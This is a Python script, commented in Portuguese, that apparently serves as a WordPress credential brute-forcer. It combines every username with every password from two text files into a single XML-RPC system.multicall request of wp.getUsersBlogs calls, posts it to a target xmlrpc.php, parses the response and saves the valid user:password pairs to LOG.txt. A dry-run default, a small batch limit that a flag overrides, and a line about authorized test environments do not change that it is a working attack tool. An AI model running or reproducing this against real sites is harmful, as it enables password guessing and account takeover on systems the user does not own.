#!/usr/bin/env python3
# -*- coding: utf-8 -*-
r"""
system.multicall.py

Le usuarios.txt e senhas.txt da MESMA pasta deste script e monta UMA
unica chamada XML-RPC system.multicall (um unico array externo),
contendo um struct wp.getUsersBlogs para cada combinacao usuario x senha.

Estrutura da pasta:
    system.multicall.py
    usuarios.txt
    senhas.txt

Formato dos .txt:
    - uma entrada por linha
    - linhas vazias e linhas iniciadas por # sao ignoradas
    - codificacao UTF-8 (com ou sem BOM)

Por padrao NAO envia nada: apenas mostra o resumo.
O envio e opcional via --enviar e, por seguranca, fica limitado a
MAX_ENVIO_PADRAO combinacoes, salvo --forcar-envio explicito.

Quando o envio e feito, a resposta XML-RPC e interpretada e SOMENTE as
credenciais validas (usuario e senha) sao gravadas em LOG.txt, na mesma
pasta, uma por linha no formato usuario:senha. Se nenhuma credencial for
valida, LOG.txt nao e alterado.
"""

from __future__ import annotations

import argparse
import urllib.error
import urllib.request
import xml.etree.ElementTree as ET
from pathlib import Path

# Arquivos procurados na mesma pasta deste script
BASE_DIR = Path(__file__).resolve().parent
ARQ_USUARIOS = BASE_DIR / "usuarios.txt"
ARQ_SENHAS = BASE_DIR / "senhas.txt"

# Alvo padrao; pode ser sobrescrito com --url
ALVO = "https://seu-site-aqui.com.br/xmlrpc.php"

# Limite de seguranca para envio acidental de lotes grandes
MAX_ENVIO_PADRAO = 10

# Arquivo gerado somente com credenciais validas (usuario:senha)
LOG_PATH = BASE_DIR / "LOG.txt"


def ler_linhas(caminho: Path) -> list[str]:
    """Le um arquivo texto: uma entrada por linha, ignorando vazias e #."""
    if not caminho.is_file():
        raise SystemExit(f"ERRO: arquivo nao encontrado: {caminho}")

    entradas: list[str] = []
    for linha_bruta in caminho.read_text(encoding="utf-8-sig").splitlines():
        valor = linha_bruta.strip()
        if not valor or valor.startswith("#"):
            continue
        entradas.append(valor)
    return entradas


def escapar_xml(valor: str) -> str:
    """Evita quebrar o XML se usuario/senha contiverem &, < ou >."""
    return (
        str(valor)
        .replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
    )


def struct_chamada(usuario: str, senha: str) -> str:
    """
    Monta UMA chamada interna (um <value><struct>):
        methodName = wp.getUsersBlogs
        params     = [usuario, senha]
    """
    return (
        "<value><struct>"
        "<member><name>methodName</name>"
        "<value><string>wp.getUsersBlogs</string></value>"
        "</member>"
        "<member><name>params</name><value><array><data>"
        f"<value><string>{escapar_xml(usuario)}</string></value>"
        f"<value><string>{escapar_xml(senha)}</string></value>"
        "</data></array></value>"
        "</member>"
        "</struct></value>"
    )


def gerar_pares(usuarios: list[str], senhas: list[str]) -> list[tuple[str, str]]:
    """
    Produto cartesiano: cada usuario combinado com cada senha.
    Ex.: 2 usuarios x 3 senhas = 6 pares = 6 structs no mesmo array.
    """
    return [
        (usuario, senha)
        for usuario in usuarios
        for senha in senhas
    ]


def montar_multicall(pares: list[tuple[str, str]]) -> str:
    """Coloca TODOS os structs dentro do MESMO array externo."""
    chamadas = "\n".join(
        struct_chamada(usuario, senha)
        for usuario, senha in pares
    )

    return f'''<?xml version="1.0" encoding="UTF-8"?>
<methodCall>
  <methodName>system.multicall</methodName>
  <params>
    <param>
      <value>
        <array>
          <data>
{chamadas}
          </data>
        </array>
      </value>
    </param>
  </params>
</methodCall>'''


def verificar_estrutura(xml_texto: str) -> int:
    """Confere quantos structs existem no array externo do multicall."""
    root = ET.fromstring(xml_texto)
    structs = root.findall("./params/param/value/array/data/value/struct")
    return len(structs)


def decodificar_valor_xmlrpc(elem):
    """Converte um elemento <value> XML-RPC em objeto Python."""
    filhos = list(elem)
    if not filhos:
        return elem.text or ""
    node = filhos[0]
    tag = node.tag

    if tag == "string":
        return node.text or ""
    if tag in ("int", "i4", "i8"):
        try:
            return int((node.text or "0").strip())
        except ValueError:
            return node.text
    if tag == "boolean":
        return (node.text or "").strip() in ("1", "true", "True")
    if tag == "double":
        try:
            return float((node.text or "0").strip())
        except ValueError:
            return node.text
    if tag == "nil":
        return None
    if tag == "base64":
        return node.text or ""
    if tag == "array":
        data = node.find("data")
        if data is None:
            return []
        return [decodificar_valor_xmlrpc(v) for v in data.findall("value")]
    if tag == "struct":
        resultado = {}
        for member in node.findall("member"):
            nome_el = member.find("name")
            valor_el = member.find("value")
            if nome_el is not None and valor_el is not None:
                resultado[nome_el.text or ""] = decodificar_valor_xmlrpc(valor_el)
        return resultado
    return node.text or ""


def interpretar_resposta(xml_texto: str):
    """
    Retorna:
      ("ok", lista)   -> array de resultados, um por chamada do multicall
      ("fault", dict) -> falha geral do XML-RPC (ex.: -32700)
      ("erro", str)   -> resposta que nao e XML-RPC valido
    """
    try:
        root = ET.fromstring(xml_texto)
    except Exception as exc:
        return "erro", f"{type(exc).__name__}: {exc}"

    fault = root.find("fault")
    if fault is not None:
        valor = fault.find("value")
        dados = decodificar_valor_xmlrpc(valor) if valor is not None else {}
        return "fault", dados

    valor_raiz = root.find("./params/param/value")
    if valor_raiz is None:
        return "erro", "resposta sem params/param/value"

    dados = decodificar_valor_xmlrpc(valor_raiz)
    if not isinstance(dados, list):
        return "erro", "resposta nao contem um array de resultados"
    return "ok", dados


def contem_dados_de_blog(valor) -> bool:
    """Confirma que o item e um retorno real de wp.getUsersBlogs (sucesso)."""
    if isinstance(valor, dict):
        if any(chave in valor for chave in ("blogid", "blogName", "isAdmin")):
            return True
        return any(contem_dados_de_blog(v) for v in valor.values())
    if isinstance(valor, list):
        return any(contem_dados_de_blog(v) for v in valor)
    return False


def gravar_log_sucessos(sucessos: list[tuple[str, str]]) -> None:
    """Acrescenta (sem duplicar) usuario:senha validos em LOG.txt."""
    linhas = []
    if LOG_PATH.is_file():
        linhas = [
            linha.strip()
            for linha in LOG_PATH.read_text(encoding="utf-8-sig").splitlines()
            if linha.strip()
        ]

    novas = []
    for usuario, senha in sucessos:
        linha = f"{usuario}:{senha}"
        if linha not in linhas and linha not in novas:
            novas.append(linha)

    if not novas:
        return

    linhas.extend(novas)
    LOG_PATH.write_text("\n".join(linhas) + "\n", encoding="utf-8")


def main() -> int:
    parser = argparse.ArgumentParser(
        description="Monta um system.multicall com usuarios.txt x senhas.txt"
    )
    parser.add_argument(
        "--enviar",
        action="store_true",
        help="Faz o POST no alvo (padrao: apenas monta e imprime o XML)",
    )
    parser.add_argument(
        "--url",
        default=ALVO,
        help=f"URL do xmlrpc.php (padrao: {ALVO})",
    )
    parser.add_argument(
        "--forcar-envio",
        action="store_true",
        help=(
            f"Permite enviar mais de {MAX_ENVIO_PADRAO} chamadas em um "
            "unico POST; use somente em ambiente de teste autorizado"
        ),
    )
    args = parser.parse_args()

    usuarios = ler_linhas(ARQ_USUARIOS)
    senhas = ler_linhas(ARQ_SENHAS)

    if not usuarios:
        raise SystemExit(f"ERRO: nenhum usuario valido em {ARQ_USUARIOS}")
    if not senhas:
        raise SystemExit(f"ERRO: nenhuma senha valida em {ARQ_SENHAS}")

    pares = gerar_pares(usuarios, senhas)
    xml_texto = montar_multicall(pares)
    total_structs = verificar_estrutura(xml_texto)

    print(f"Arquivo de usuarios: {ARQ_USUARIOS}")
    print(f"Arquivo de senhas:   {ARQ_SENHAS}")
    print(f"Usuarios lidos:      {len(usuarios)}")
    print(f"Senhas lidas:        {len(senhas)}")
    print(f"Combinacoes:         {len(pares)} (usuario x senha)")
    print(f"Structs no array:    {total_structs}")
    print(f"Tamanho do XML:      {len(xml_texto.encode('utf-8'))} bytes")
    print(f"Arquivo de log:      {LOG_PATH}")

    if not args.enviar:
        print("Dry-run: nada foi enviado. Use --enviar para fazer o POST.")
        return 0

    if len(pares) > MAX_ENVIO_PADRAO and not args.forcar_envio:
        raise SystemExit(
            f"ERRO: {len(pares)} chamadas em um unico POST excede o limite "
            f"de seguranca ({MAX_ENVIO_PADRAO}). Use --forcar-envio somente "
            "em ambiente de teste autorizado."
        )

    requisicao = urllib.request.Request(
        args.url,
        data=xml_texto.encode("utf-8"),
        headers={"Content-Type": "text/xml; charset=utf-8"},
        method="POST",
    )

    try:
        with urllib.request.urlopen(requisicao, timeout=30) as resposta:
            status = resposta.status
            corpo = resposta.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as erro:
        status = erro.code
        corpo = erro.read().decode("utf-8", errors="replace")
        print(f"\nHTTP {status}")
        print(corpo)
        return 1
    except Exception as erro:
        print(f"\nERRO na requisicao: {type(erro).__name__}: {erro}")
        return 1

    print(f"\nHTTP {status}")

    tipo, resultado = interpretar_resposta(corpo)
    if tipo == "fault":
        print("Falha XML-RPC geral:", resultado)
        return 1
    if tipo == "erro":
        print("Resposta nao reconhecida:", resultado)
        print(corpo)
        return 1

    total_resultados = len(resultado)
    if total_resultados != len(pares):
        print(
            f"AVISO: enviadas {len(pares)} chamadas, "
            f"recebidas {total_resultados} respostas."
        )

    sucessos: list[tuple[str, str]] = []
    falhas = 0

    for indice, item in enumerate(resultado):
        eh_fault = isinstance(item, dict) and "faultCode" in item
        if not eh_fault and contem_dados_de_blog(item):
            if indice < len(pares):
                sucessos.append(pares[indice])
            else:
                sucessos.append(("<sem-par>", "<sem-par>"))
        else:
            falhas += 1

    print(
        f"Respostas processadas: {total_resultados} | "
        f"falhas/faults: {falhas} | sucessos: {len(sucessos)}"
    )

    if sucessos:
        gravar_log_sucessos(sucessos)
        print(f"Credenciais validas gravadas em: {LOG_PATH}")
        for usuario, _ in sucessos:
            print(f"  usuario com credencial valida: {usuario}")
    else:
        print("Nenhuma credencial valida encontrada; LOG.txt nao foi alterado.")

    return 0


if __name__ == "__main__":
    raise SystemExit(main())